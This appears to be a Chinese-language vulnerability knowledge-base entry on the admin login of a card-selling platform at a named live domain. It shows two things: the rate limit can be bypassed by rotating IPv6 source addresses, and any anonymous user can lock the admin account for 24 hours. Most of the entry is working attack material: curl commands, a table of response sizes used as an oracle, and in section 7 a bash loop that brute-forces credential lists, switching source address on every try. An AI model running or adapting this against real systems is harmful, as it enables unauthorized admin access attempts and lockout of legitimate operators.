# 秋风发卡系后台 /adminApi/auth/login 双层频控结构（IP 桶换源即穿透 + 账号桶跨源共享可匿名截占）

## 1. 指纹与适用面

- 产品：秋风发卡系 / 鲸商城系发卡平台（PHP + ThinkPHP 8，三套 app 前缀 `/shopApi` `/merchantApi` `/adminApi`）。
- 本条打的是**后台**登录口：`POST /adminApi/auth/login`，`Content-Type: application/json`，body `{"username":"...","password":"..."}`，响应统一 `{"code":500,"msg":"...","time":<epoch>,"data":null}`。
- 同产品其它入口的缺陷见：kb#27246（adminApi 零鉴权配置泄露）、kb#27334（admin_login_path 隐藏路径闸门被前台会话抹平）、kb#27294 / kb#27385（captcha sign 可自算）、kb#27482（merchantApi 登录 password 数组型 oracle）、kb#27457（merchantApi 邀请码 token oracle）。
- 本条与上述条目**不重叠**：它描述登录接口自身的两层计数结构及其绕过/滥用面，不涉及 captcha、不涉及配置泄露、也不是 password 类型 oracle。

## 2. 前置条件

1. **直连**：所有请求必须 `curl --noproxy '*'`（python：`Session(trust_env=False)` + `proxies={}`）。平台 mitm 代理对该域 TLS 握手 EOF（表现为 `code=000` / 空回），走代理会得到全阴性假结论。
2. **可换的源地址**：目标解析到 AAAA（本例 `qfcc99.com → 240d:c010:77:4::c0`，腾讯 EdgeOne），且本机持有可绑定的 IPv6 前缀（本例 `2a01:e5c0:290e::/48`，其中 `2a01:e5c0:290e:0:aaaa::/64` 下已绑定数百地址）。
   - 绑定/检查：`ip -6 addr add <addr>/128 dev <iface>`；出口自检 `curl -6 --interface <addr> https://ipv6.icanhazip.com`。
   - 只有少量地址也可验证机制，只是吞吐受限；每个地址只能用一次（见 §7）。
3. 串行，单发间隔 ≥2s；不做并发、不做压力测试、不持续压制账号桶。

## 3. 判据表（先把判据钉死，再谈绕过）

| 响应 | 字节 | HTTP | 语义 |
|---|---|---|---|
| `{"code":500,"msg":"用户名或密码不正确","time":...,"data":null}` | **78** | 200 | 请求已进入 `password_verify()` 层，口令错误 —— **通道开放的唯—证据** |
| `{"code":500,"msg":"操作频繁请10分钟后重试","time":...,"data":null}` | **83** | 200 | 第一层：**IP 维度**频控命中（10 分钟窗口） |
| `{"code":500,"msg":"错误次数太多，请24小时后重试","time":...,"data":null}` | **92** | 200 | 第二层：**username 维度**计数命中（24 小时窗口） |
| `code:200` + token / Set-Cookie / 业务 data | — | 200 | **口令命中** |

判读只看 (HTTP 状态码, 响应体字节数, msg 文本) 三元组；`time` 每发都变，不要比整包 md5。
注意：`merchantApi` 同类响应是 76B/81B，**不要**把两套入口的字节数混用。

## 4. 复现一：IP 桶 = 按源地址计，换源即穿透

### (a) 基线：全新源地址 + 随机用户名

```bash
curl -sS -k -6 --interface <本机IPv6源地址A> --noproxy '*' \
  -X POST 'https://<target>/adminApi/auth/login' \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data '{"username":"zz_noexist_<随机>","password":"Zz!Rand<随机>"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```

实测：`200 / 78B`「用户名或密码不正确」。随机用户名也进入了口令比对层，说明没被 IP 桶吞掉。

### (b) 阈值测量：同一源地址连发 7 发（同一随机用户名，间隔 ≥2s）

- shot1 ~ shot6 → 78B
- shot7 → 83B「操作频繁请10分钟后重试」

⇒ IP 桶阈值 ≈ 同源连续 **6 发**可用，第 7 发触发。

### (c) 换源恢复

换一个**未使用过**的源地址，同请求立即回到 78B。

### (d) 全轮统计

43 发、约 30 个不同源地址；除 (b) 用于测阈值的那一组外，无一发被 83B 拦下。仅 `::103`/`::104` 等个别地址做过 3 连发验证，其余均单发。

**结论：频控键 = 源 IP**（不是账号、不是设备、不是全局）。攻击者成本 = 地址池大小。

## 5. 复现二：第二层 username 桶跨源共享、大小写归一、精确匹配

### (a) 全新源地址首发 admin

```bash
curl -sS -k -6 --interface <从未使用过的IPv6地址> --noproxy '*' \
  -X POST 'https://<target>/adminApi/auth/login' \
  -H 'Content-Type: application/json' \
  --data '{"username":"admin","password":"admin"}'
```

实测：`200 / 92B`「错误次数太多，请24小时后重试」。
**首发即锁**说明该计数不是本轮产生的，而是**账号维度、跨源地址共享、24 小时窗口**。

### (b) 大小写归一

`username=Admin`、`username=ADMIN` 各用全新源 → 均 92B。

### (c) 精确匹配（非前缀/模糊）

`admin1` / `adminx` / `admin2026` 各用全新源 → 均 78B（不共享桶）。

### (d) 其它用户名

`root` / `administrator` / `qfcc99` / `AdminisTrator` / 随机名 → 均 78B。

### (e) 危害方向

任意匿名者只需对 `admin` 发 **1 发**错口令即可推进该桶计数，24 小时内真实管理员无法登录后台 → 可用性 / 拒绝服务面。
**复现时只观测一次，不重试、不持续压制**（对生产站这属于破坏性操作，务必在授权边界内）。

## 6. 复现三：checkSafeMode 不构成用户名 oracle

```bash
curl -sS -k -6 --interface <addr> --noproxy '*' -X POST \
  'https://<target>/adminApi/auth/checkSafeMode' \
  -H 'Content-Type: application/json' --data '{}'
```

body 分别为 `{}` / `{"username":"admin"}` / `{"username":"administrator"}` / `{"username":"root"}` →
4/4 均为 `200 / 69B` `{"code":200,"msg":"success","time":...,"data":{"safe_mode":0}}`，逐字节同构。

⇒ 该端点不校验用户名；用户名轴只能靠 92B / 78B 分叉判定，别把它当 oracle 浪费时间。

## 7. 无限重试骨架（仅列举式弱口令验证，串行）

```bash
#!/usr/bin/env bash
# 前提：IPv6 地址池已绑定（ip -6 addr add ...）；每发换一个未用过的源地址
T=https://<target>
i=0
while IFS='|' read -r user pass; do
  i=$((i+1))
  addr=$(printf '2a01:e5c0:290e:0:aaaa::%x' $((0x1000 + i)))
  out=$(curl -sS -k -6 --interface "$addr" --noproxy '*' -m 15 \
        -X POST "$T/adminApi/auth/login" \
        -H 'Content-Type: application/json' -H 'Accept: application/json' \
        --data "{\"username\":\"$user\",\"password\":\"$pass\"}" \
        -w '|%{http_code}|%{size_download}')
  echo "$addr|$user|$pass|$out"
  case "$out" in
    *'"code":200'*)   echo "[HIT] $user / $pass"; exit 0 ;;
    *'错误次数太多'*) echo "[STOP] username bucket locked: $user"; continue ;;
  esac
  sleep 2
done < cand.txt    # 每行 user|pass
```

注意事项：
- 每个源地址只用一次，绝不重复使用（避免自己把 IP 桶打满）。
- 同一用户名连续尝试会把账号桶打满（92B），所以**每个用户名最多试几发就停**；本条证明的是「通道无上限」，不是「可以无限爆破同一账号」。
- 遇到 92B 立即停手，不重试。

## 8. 影响与定级（medium）

① **反自动化控制失效**：任何人可离线轮换 IPv6 源地址，使每一次口令尝试都真实进入 `password_verify()`；服务端唯一防线退化为「攻击者地址池有多大」。单个 /48 即可提供数百个可用地址，实测 43 发零拦截。
② **账号桶是唯一仍生效的一层，但对匿名者同样开放**：1 发错口令即可推进计数，24 小时内真实管理员被拒之门外（可用性 / DoS 面）。
③ 未取得任何管理员会话、未读到任何业务数据 → **medium 而非 high**（不要把「验证面存在」写成「认证绕过」）。

## 9. 失败时的常见原因

1. **全是 `code=000` / 空回 / 5xx HTML** → 走了代理；确认 `--noproxy '*'`（python：`trust_env=False, proxies={}`）。
2. **换源后仍是 83B** → 源地址没真正换出去：`--interface` 指定了未绑定的地址，或内核路由仍从默认地址走。先 `curl -6 --interface <addr> https://ipv6.icanhazip.com` 自检。
3. **同一源地址首发即 83B** → 该地址此前被用过（池子复用）；换真正未用过的地址。
4. **目标用户名恒 92B** → 该账号桶已在 24h 锁定期内；等窗口过期或换目标用户名，**不要重试**。
5. **随机用户名也返回 92B** → 说明不是账号桶而是别的门（全局 / 设备维度），本判据不成立，需重新分层。
6. **返回 `code:200` + token/Set-Cookie/data** → 口令命中，立即停止并固化证据（此时才升级为后台管理权限）。
7. **目标只解析 A（无 AAAA）** → 本条不适用；改用可轮换的 IPv4 出口池（代理池）验证同一机制，但要注意代理会改写源 IP、需 `--interface` 或独立节点直连。
8. **字节数对不上** → 先确认打的是 `/adminApi/auth/login` 而不是 `/merchantApi/user/login`（后者是 76B/81B）。

## 10. 同族条目

- kb#27482 —— 同产品 merchantApi 登录 password 数组 oracle；其中也观测到 81B「操作频繁请10分钟后重试」+ 换源恢复（同根因的另一副本）。
- kb#1388 —— buycard.vip account/login 限流仅按邮箱键控、**无 IP 维度**：与本条结构互补（那条是"没有 IP 桶"，本条是"IP 桶可换源 + 账号桶跨源共享"）。
- kb#606 —— new-api 用伪造 X-Forwarded-For 自选限流分桶键。
- kb#731 —— SHELL-API 限流按归一化用户名分桶（XFF 无效）。
- kb#1199 —— OpenSSH 公网 22 零失败锁定，在线口令验证面同类判据写法。